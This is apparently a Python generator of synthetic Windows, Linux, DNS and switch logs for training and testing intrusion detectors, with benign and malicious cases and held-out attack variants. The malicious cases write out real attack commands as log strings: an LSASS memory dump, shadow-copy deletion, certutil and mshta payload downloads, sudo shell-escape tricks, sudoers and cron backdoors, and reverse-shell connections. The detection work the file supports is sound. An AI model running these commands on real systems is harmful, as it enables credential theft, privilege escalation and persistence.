"""Synthetic raw logs only: nothing here sends traffic. Benign and malicious cases overlap on purpose."""
import json
import random
import string
from datetime import datetime, timezone

START = datetime(2026, 12, 1, tzinfo=timezone.utc).timestamp()
USERS = [f"user{i:02d}" for i in range(40)]
SPNS = [f"svc_{n}" for n in ("sql", "web", "backup", "sap", "crm", "print", "mail", "wiki", "git", "ci", "erp", "bi")]
WINHOSTS = ["app01", "files01", "dc01"]
SERVERS = {"pay-api": "10.10.0.10", "merchant-portal": "10.10.0.20", "recon-db": "10.10.0.30", "support-assistant": "10.10.0.40", "app01": "10.10.0.61", "files01": "10.10.0.62"}
at = lambda t: datetime.fromtimestamp(t, timezone.utc)


def win(t, event_id, host="dc01", **data):
    return "windows", json.dumps({"TimeCreated": at(t).isoformat(), "EventID": event_id, "Computer": f"{host}.lab.local", "EventData": data})


def logon(t, user, ip, ok, host="dc01"):
    return win(t, 4624 if ok else 4625, host, TargetUserName=user, IpAddress=ip)


def tgs(t, user, ip, spn, rc4=True):
    return win(t, 4769, TargetUserName=f"{user}@LAB.LOCAL", IpAddress=f"::ffff:{ip}", ServiceName=spn, TicketEncryptionType="0x17" if rc4 else "0x12")


def ssh(t, user, ip, ok, host):
    return "linux", f"{at(t).isoformat()} {host} sshd[811]: {'Accepted' if ok else 'Failed'} password for {user} from {ip} port 50222 ssh2"


def sudo(t, user, host, cmd):
    return "linux", f"{at(t).isoformat()} {host} sudo: {user} : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND={cmd}"


def refused(t, user, host, cmd):
    return "linux", f"{at(t).isoformat()} {host} sudo: {user} : command not allowed ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND={cmd}"


def setuid(t, user, host, path):
    """auditd writes one record with the program and one with the file."""
    stamp = f"node={host} type=%s msg=audit({t:.3f}:{int(t * 1000) % 1000000})"
    return [("linux", stamp % "SYSCALL" + f': arch=c000003e syscall=268 success=yes a2=9ed auid=1001 comm="chmod" key="setuid_bit" SYSCALL=fchmodat AUID="{user}"'),
            ("linux", stamp % "PATH" + f': item=0 name="{path}" mode=0100755 nametype=NORMAL')]


def sudoers(t, user, host, tool="tee"):
    return "linux", f'node={host} type=SYSCALL msg=audit({t:.3f}:993): arch=c000003e syscall=257 success=yes auid=1001 comm="{tool}" exe="/usr/bin/{tool}" key="sudoers_write" SYSCALL=openat AUID="{user}"'


def cron(t, user, host):
    return "linux", f'node={host} type=SYSCALL msg=audit({t:.3f}:991): arch=c000003e syscall=257 success=yes auid=1001 comm="tee" exe="/usr/bin/tee" key="cron_persist" AUID="{user}"'


def proc(t, user, host, command):
    return win(t, 4688, host, SubjectUserName=user, NewProcessName=command.split()[0], CommandLine=command)


def persist(t, user, host, how, value):
    if how == "run_key":
        return win(t, 4657, host, SubjectUserName=user, ObjectName=r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", ObjectValueName="Updater", NewValue=value)
    if how == "task":
        return win(t, 4698, host, SubjectUserName=user, TaskName="\\Updater", TaskContent=f"<Command>{value}</Command>")
    if how == "service":
        return win(t, 4697, host, SubjectUserName=user, ServiceName="Updater", ServiceFileName=value)
    source, raw = win(t, 20, host, User=f"LAB\\{user}", Name="Updater", Type="Command Line", Destination=value)      # Sysmon, WMI consumer
    return source, json.dumps(json.loads(raw) | {"Provider": "Microsoft-Windows-Sysmon"})


def unit(t, user, host):
    return "linux", f'node={host} type=SYSCALL msg=audit({t:.3f}:992): arch=c000003e syscall=257 success=yes auid=1001 comm="tee" exe="/usr/bin/tee" key="systemd_persist" SYSCALL=openat AUID="{user}"'


def connect(t, user, host, tool, ip, port):
    """auditd writes one record with the program and a second one with the address."""
    stamp = f"node={host} type=%s msg=audit({t:.3f}:{int(t * 1000) % 1000000})"
    return [("linux", stamp % "SYSCALL" + f': arch=c000003e syscall=42 success=yes auid=1001 comm="{tool}" key="outbound" SYSCALL=connect AUID="{user}"'),
            ("linux", stamp % "SOCKADDR" + f": saddr=0200 SADDR={{ saddr_fam=inet laddr={ip} lport={port} }}")]


def dns(t, ip, name):
    d = at(t)
    return "fortigate", f'date={d:%Y-%m-%d} time={d:%H:%M:%S} tz="+0000" devname="fgt-lab" type="utm" subtype="dns" srcip={ip} dstip=10.10.0.2 qname="{name}"'


def arp(t, ip, victim, n=1):
    d = at(t)
    return "cisco", f"{d:%b %d %Y %H:%M:%S} UTC: sw-lab %SW_DAI-4-DHCP_SNOOPING_DENY: {n} Invalid ARPs (Res) on Gi1/0/5, vlan 10.([0050.56aa.0001/{ip}/0050.56aa.0002/{victim}/{d:%H:%M:%S} UTC])"


def junk(r, n, alphabet=string.ascii_lowercase + "234567"):
    return "".join(r.choices(alphabet, k=n))


def benign(r, t, ip):
    times = lambda n: sorted(t + r.uniform(0, 290) for _ in range(n))
    u, kind = r.choice(USERS), r.choice(["office", "nat", "admin", "cdn", "web", "legacy", "arp_glitch", "winadmin", "linuxops", "quiet", "quiet"])
    first = r.random() < .5      # half of all administrators log on once, as attackers do, so a logon count proves nothing
    if kind == "quiet":     # most five-minute windows in real life: one person, a logon or two, maybe a typo
        return kind, [logon(x, u, ip, r.random() > .35) for x in times(r.randint(1, 3))]
    if kind == "office":
        out = [logon(x, u, ip, r.random() > .35) for x in times(r.randint(1, 7))]
        return kind, out + [tgs(x, u, ip, r.choice(SPNS), False) for x in times(r.randint(0, 5))]
    if kind == "nat":       # shared address, busy or quiet: several people mistype after a password change
        return kind, [logon(x, r.choice(USERS), ip, r.random() > .3) for x in times(r.choice([r.randint(2, 7), r.randint(8, 28)]))]
    if kind == "admin":
        ts, host = times(7), r.choice(["recon-db", "support-assistant"])
        out = [ssh(ts[0], u, ip, r.random() > .3, host)] * first + [ssh(ts[1], u, ip, True, host)]
        out += [sudo(x, u, host, "/usr/bin/systemctl restart app") for x in ts[2:2 + r.randint(1, 4)]]
        if r.random() < .25:     # administrators do open root shells, edit sudo rules and mistype
            out.append(sudo(ts[2] + 1, u, host, "/usr/bin/bash"))
        if r.random() < .12:
            out += [sudo(ts[3], u, host, "/usr/sbin/visudo"), sudoers(ts[3] + 1, u, host, "visudo")]
        if r.random() < .1:
            out.append(refused(ts[2] + 2, u, host, "/usr/bin/systemctl"))
        if r.random() < .04:
            out.append(sudo(ts[4], u, host, "/usr/bin/find /srv -name old -exec sh -c gzip {} ;"))
        if r.random() < .02:
            out += setuid(ts[4] + 1, u, host, "/usr/local/bin/backup-helper")
        return kind, out + ([cron(ts[6], u, host)] if r.random() < .3 else [])
    if kind == "cdn":       # hashed asset names look a little like tunnelling
        return kind, [dns(x, ip, f"{junk(r, r.randint(10, 26), '0123456789abcdef')}.cdn.example") for x in times(r.randint(4, 35))]
    if kind == "web":
        return kind, [dns(x, ip, f"{r.choice(['www', 'mail', 'api', 'static', 'login'])}.site{r.randint(1, 9)}.example") for x in times(r.randint(5, 80))]
    if kind == "legacy":    # old application still using RC4
        return kind, [tgs(x, u, ip, s) for x, s in zip(times(4), r.sample(SPNS, r.randint(1, 4)))]
    if kind == "winadmin":  # installs software; a few management tools really do use encoded commands
        host, ts = r.choice(WINHOSTS), times(12)
        out = [logon(ts[0], u, ip, r.random() > .3, host)] * first + [logon(ts[1], u, ip, True, host)]
        out += [proc(x, u, host, r.choice(["C:\\Windows\\System32\\mmc.exe", "powershell.exe Get-Service", "msiexec.exe /i app.msi", "net user alice"])) for x in ts[2:2 + r.randint(1, 6)]]
        if r.random() < .5:
            out += [persist(x, u, host, r.choice(["run_key", "task", "service"]), "C:\\Program Files\\App\\app.exe") for x in ts[9:9 + r.randint(1, 2)]]
        return kind, out + ([proc(ts[11], u, host, f"powershell.exe -enc {junk(r, 40)}")] if r.random() < .08 else [])
    if kind == "linuxops":  # deploys services and calls ordinary network ports
        host, ts = r.choice(["recon-db", "support-assistant"]), times(14)
        out = [ssh(ts[0], u, ip, r.random() > .3, host)] * first + [ssh(ts[1], u, ip, True, host), sudo(ts[2], u, host, "/usr/bin/systemctl daemon-reload")]
        out += [unit(x, u, host) for x in ts[3:3 + r.randint(0, 2)]]
        for x in ts[5:5 + r.randint(0, 7)]:
            out += connect(x, u, host, r.choice(["curl", "apt", "python3", "psql"]), "10.10.0.30", r.choice([443, 80, 5432, 8080, 9090]))
        return kind, out + (connect(ts[13], u, host, "nc", "10.10.0.30", 5432) if r.random() < .06 else [])      # a quick port check
    return kind, [arp(x, ip, "10.10.0.20") for x in times(r.randint(1, 3))]


def malicious(r, t, ip, kind=None):
    times = lambda n: sorted(t + r.uniform(0, 290) for _ in range(n))
    again = lambda log: [log] * (r.random() < .5)      # attackers reconnect as often as administrators, so a logon count proves nothing
    u, kind = r.choice(USERS), kind or r.choice(["spray", "roast", "arp", "tunnel", "linux", "winpersist", "shell", "privesc"])
    if kind == "spray":
        n = r.randint(5, 30)
        return kind, [logon(x, v, ip, False) for x, v in zip(times(n), r.sample(USERS, n))]
    if kind == "roast":
        n = r.randint(3, 12)
        return kind, [tgs(x, u, ip, s) for x, s in zip(times(n), r.sample(SPNS, n))]
    if kind == "arp":
        return kind, [arp(x, ip, "10.10.0.20", r.randint(1, 4)) for x in times(r.randint(2, 15))]
    if kind == "tunnel":
        return kind, [dns(x, ip, f"{junk(r, r.randint(22, 55))}.t.evil.example") for x in times(r.randint(12, 90))]
    if kind == "linux":
        n, host = r.randint(2, 12), r.choice(["recon-db", "support-assistant"])
        looks = r.randint(0, 3)      # varied, so the model cannot learn an exact sudo count
        ts = times(n + looks + 3)
        return kind, ([ssh(x, u, ip, False, host) for x in ts[:n]] + [ssh(ts[n], u, ip, True, host), *again(ssh(ts[n] + 1, u, ip, True, host)),
                *(sudo(x, u, host, "/usr/bin/id") for x in ts[n + 1:n + 1 + looks]),
                sudo(ts[-2], u, host, "/usr/bin/tee /etc/cron.d/sync"), cron(ts[-1], u, host)])
    if kind == "winpersist":       # a guessed or stolen password, attack commands, then a way back in
        host, ts = r.choice(WINHOSTS), times(16)
        out = [logon(x, u, ip, False, host) for x in ts[:r.randint(0, 6)]] + [logon(ts[7], u, ip, True, host)] + again(logon(ts[7] + 1, u, ip, True, host))
        out += [proc(x, u, host, r.choice([f"powershell.exe -nop -enc {junk(r, 60)}", "rundll32.exe comsvcs.dll, MiniDump 612 C:\\t.dmp full", "vssadmin.exe delete shadows /all",
                "certutil.exe -urlcache -f http://10.20.0.9/a a.exe", "net.exe user support P4ss /add"])) for x in ts[8:8 + r.randint(0, 3)]]
        return kind, out + [persist(x, u, host, r.choice(["run_key", "task", "service", "wmi"]), "C:\\Users\\Public\\a.exe") for x in ts[12:12 + r.randint(1, 3)]]
    if kind == "shell":            # a reverse shell, sometimes with a systemd unit to keep it
        host, ts = r.choice(["recon-db", "support-assistant"]), times(16)
        out = [ssh(x, u, ip, False, host) for x in ts[:r.randint(0, 6)]] + [ssh(ts[7], u, ip, True, host)] + again(ssh(ts[7] + 1, u, ip, True, host))
        for x in ts[8:8 + r.randint(1, 3)]:
            out += connect(x, u, host, r.choice(["bash", "sh", "nc", "python3"]), "10.20.0.66", r.choice([4444, 1337, 9001, 443, r.randint(20000, 60000)]))
        return kind, out + ([unit(ts[14], u, host)] if r.random() < .5 else [])
    if kind == "privesc":          # an ordinary account becomes root, or keeps a way to do so again
        host, ts = r.choice(["recon-db", "support-assistant"]), times(16)
        out = [ssh(x, u, ip, False, host) for x in ts[:r.randint(0, 6)]] + [ssh(ts[7], u, ip, True, host)] + again(ssh(ts[7] + 1, u, ip, True, host))
        out += [refused(x, u, host, "/usr/bin/cat /etc/shadow") for x in ts[8:8 + r.randint(0, 3)]]
        for x, how in zip(ts[11:], r.sample(["trick", "setuid", "sudoers"], r.randint(1, 3))):
            if how == "trick":
                out.append(sudo(x, u, host, r.choice(["/usr/bin/find . -exec /bin/sh ; -quit", "/usr/bin/vim -c :!/bin/sh", "/usr/bin/awk BEGIN {system(\"/bin/sh\")}",
                                                      "/usr/bin/env /bin/sh", "/usr/bin/python3 -c import os; os.system(\"/bin/sh\")", "/tmp/update"])))
            elif how == "setuid":
                out += setuid(x, u, host, r.choice(["/tmp/.x", "/var/tmp/sh", "/usr/local/bin/ping6"]))
            else:
                out += [sudo(x, u, host, f"/usr/bin/tee /etc/sudoers.d/{u}"), sudoers(x + .1, u, host)]
        return kind, out + ([r.choice([cron, unit])(ts[15], u, host)] if r.random() < .4 else [])      # root first, then a backdoor
    if kind == "drift_privesc":    # unseen variant: valid password, then a shell typed inside a pager or editor, which sudo does not log
        host, ts = r.choice(["recon-db", "support-assistant"]), times(2)
        return kind, [ssh(ts[0], u, ip, True, host), sudo(ts[1], u, host, r.choice(["/usr/bin/less /var/log/syslog", "/usr/bin/vim /etc/hosts", "/usr/bin/man ls"]))]
    if kind == "drift_persist":    # unseen variant: valid password, one autostart entry, a tool that is on no list
        host, ts = r.choice(WINHOSTS), times(3)
        return kind, [logon(ts[0], u, ip, True, host), proc(ts[1], u, host, "mshta.exe http://10.20.0.9/a.hta"), persist(ts[2], u, host, r.choice(["run_key", "task", "service", "wmi"]), "C:\\Users\\Public\\b.exe")]
    if kind == "drift_shell":      # unseen variant: valid password, a different tool, and port 443 to blend in
        host, ts = r.choice(["recon-db", "support-assistant"]), times(2)
        return kind, [ssh(ts[0], u, ip, True, host), *connect(ts[1], u, host, r.choice(["perl", "ruby"]), "10.20.0.66", 443)]
    if kind == "drift_tunnel":     # unseen variant: short dictionary words, slow
        words = "blue river stone cloud maple tiger lunar piano amber delta ocean vivid".split()
        return kind, [dns(x, ip, f"{r.choice(words)}{r.choice(words)}{r.randint(1, 99)}.news.example") for x in times(r.randint(8, 16))]
    if kind == "drift_spray":      # unseen variant: low and slow
        n = r.randint(2, 4)
        return kind, [logon(x, v, ip, False) for x, v in zip(times(n), r.sample(USERS, n))]
    raise ValueError(kind)


def dataset(seed, n, kinds=None):
    """n windows, half malicious. Each has its own time slot, so none can leak into another."""
    r = random.Random(seed)
    for i in range(n):
        t, ip = START + i * 300 + 1, f"10.20.{r.randint(0, 9)}.{r.randint(2, 250)}"
        bad = bool(kinds) or i % 2 == 1
        kind, logs = malicious(r, t, ip, r.choice(kinds) if kinds else None) if bad else benign(r, t, ip)
        yield int(bad), kind, logs


def campaign(r, t, ip, kind):
    """Hours of activity from one source. `held_out_*` were written before the slow checks were first run and must
    not be used to tune them. `floor_*` are slower than the checks can see, to show where they stop working."""
    def every(low, high, hours):       # event times with a random gap, in minutes
        x, out = t, []
        while x < t + hours * 3600:
            out.append(x); x += r.uniform(low, high) * 60
        return out
    words = "blue river stone cloud maple tiger lunar piano amber delta ocean vivid".split()
    syllable = lambda: r.choice("bdfgklmnprstvz") + r.choice("aeiou")
    if kind == "slow_tunnel":
        return [dns(x, ip, f"{r.choice(words)}{r.choice(words)}{r.randint(1, 99)}.news.example") for x in every(3, 12, 8)]
    if kind == "held_out_tunnel":      # pronounceable names, two levels deep, some repeated, normal browsing on top
        out = [dns(x, ip, f"{syllable()}{syllable()}{syllable()}.{r.choice(['img', 'eu', 'api'])}.parcel-status.example") for x in every(6, 16, 10)]
        return out + r.sample(out, len(out) // 10) + [dns(x, ip, f"www.site{r.randint(1, 9)}.example") for x in every(2, 20, 10)]
    if kind == "floor_tunnel":
        return [dns(x, ip, f"{r.choice(words)}{r.randint(1, 999)}.quiet.example") for x in every(20, 60, 24)]
    if kind == "slow_spray":
        return [logon(x, u, ip, False) for x, u in zip(every(10, 40, 12), r.sample(USERS, 40))]
    if kind == "held_out_spray":       # SSH over two hosts, several passwords per account, one account cracked
        users = r.sample(USERS, 12)
        out = [ssh(x, users[i % 12], ip, False, r.choice(["recon-db", "support-assistant"])) for i, x in enumerate(every(20, 70, 30))]
        return out + [ssh(t + 30 * 3600, users[0], ip, True, "recon-db")]
    if kind == "floor_spray":
        return [logon(x, u, ip, False) for x, u in zip(every(200, 300, 72), r.sample(USERS, 40))]
    if "lateral" in kind:              # from machine to machine, with a different account each time
        gap = {"lateral": (5, 45), "held_out_lateral": (40, 75), "floor_lateral": (300, 600)}[kind]
        x, here, out = t + 3 * 86400, ip, []
        if kind == "held_out_lateral":  # Windows, after three days of ordinary traffic between the same machines
            out = [logon(t + d * 86400 + r.uniform(0, 3e4), u, f"10.20.8.{n}", True, h) for d in range(4) for n, (h, u) in enumerate(zip(SERVERS, USERS))]
        for h in r.sample(sorted(SERVERS), 3):
            u = r.choice(USERS)
            out.append(logon(x, u, here, True, h) if kind == "held_out_lateral" else ssh(x, u, here, True, h))
            x, here = x + r.uniform(*gap) * 60, SERVERS[h]
        return out
    if kind == "day_users":            # each person uses one to three servers directly
        return [logon(t + d * 86400 + r.uniform(0, 3e4), u, f"10.20.8.{n}", True, h) for n, u in enumerate(USERS[:20]) for h in r.sample(sorted(SERVERS), r.randint(1, 3)) for d in range(3)]
    if kind == "day_jump":             # the same administrator takes the same route through a jump host every day
        return [log for d in range(4) for log in (ssh(t + d * 86400 + 60, "user01", ip, True, "support-assistant"), ssh(t + d * 86400 + r.uniform(300, 3000), "user01", SERVERS["support-assistant"], True, "recon-db"))]
    if kind == "day_nat":              # shared address: most people get in, about one in ten gives up
        out = []
        for u in r.sample(USERS, r.randint(15, 40)):
            x = t + r.uniform(0, 9 * 3600)
            out += [logon(x + i * 20, u, ip, False) for i in range(r.randint(0, 3))] + ([logon(x + 90, u, ip, True)] if r.random() < .9 else [])
        return out
    if kind == "day_stale":            # a service keeps using an old password for a few accounts
        return [logon(x, u, ip, False) for u in r.sample(USERS, r.randint(1, 4)) for x in every(10, 20, 12)]
    if kind == "day_web":
        return [dns(x, ip, f"{r.choice(['www', 'mail', 'api', 'static', 'login'])}.site{r.randint(1, 9)}.example") for x in every(1, 10, 9)]
    if kind == "day_reverse":          # mail server looking up every sender
        return [dns(x, ip, f"{r.randint(1, 250)}.{r.randint(0, 250)}.0.203.in-addr.arpa") for x in every(1, 10, 9)]
    if kind in ("day_cdn_shared", "day_cdn_alone"):      # hashed asset names; the second is a site only one person visits
        near = [f"{ip.rsplit('.', 1)[0]}.{i}" for i in (251, 252, 253)] if kind == "day_cdn_shared" else []
        return [dns(x, a, f"{junk(r, 16, '0123456789abcdef')}.cdn.example") for a in [ip, *near] for x in every(1, 15, 9)]
    raise ValueError(kind)


SLOW_ATTACKS = ("slow_tunnel", "held_out_tunnel", "floor_tunnel", "slow_spray", "held_out_spray", "floor_spray", "lateral", "held_out_lateral", "floor_lateral")
SLOW_BENIGN = ("day_nat", "day_stale", "day_web", "day_reverse", "day_cdn_shared", "day_cdn_alone", "day_users", "day_jump")


def scenarios(t=START + 3000):
    """Three multi-stage attacks for the demo, mixed with benign noise."""
    r = random.Random(3)
    net = [arp(t + 5 + i * 4, "10.20.1.66", "10.10.0.20", 2) for i in range(6)] + \
          [dns(t + 60 + i * 3, "10.20.1.66", f"{junk(r, 40)}.t.evil.example") for i in range(50)]
    ad = [logon(t + 10 + i * 5, u, "10.20.2.77", False) for i, u in enumerate(USERS[:18])] + \
         [logon(t + 110, "user18", "10.20.2.77", True)] + \
         [tgs(t + 130 + i * 3, "user18", "10.20.2.77", s) for i, s in enumerate(SPNS[:9])]
    h = "support-assistant"
    lin = [ssh(t + 20 + i * 4, "user05", "10.20.3.88", False, h) for i in range(9)] + \
          [ssh(t + 70, "user05", "10.20.3.88", True, h), sudo(t + 80, "user05", h, "/usr/bin/find /etc/hostname -exec /bin/sh ;"),
           sudo(t + 90, "user05", h, "/usr/bin/tee /etc/cron.d/sync"), cron(t + 92, "user05", h)]
    noise = [log for i in range(12) for log in benign(r, t, f"10.20.9.{10 + i}")[1]]
    return {"network": net, "windows_ad": ad, "linux": lin}, noise
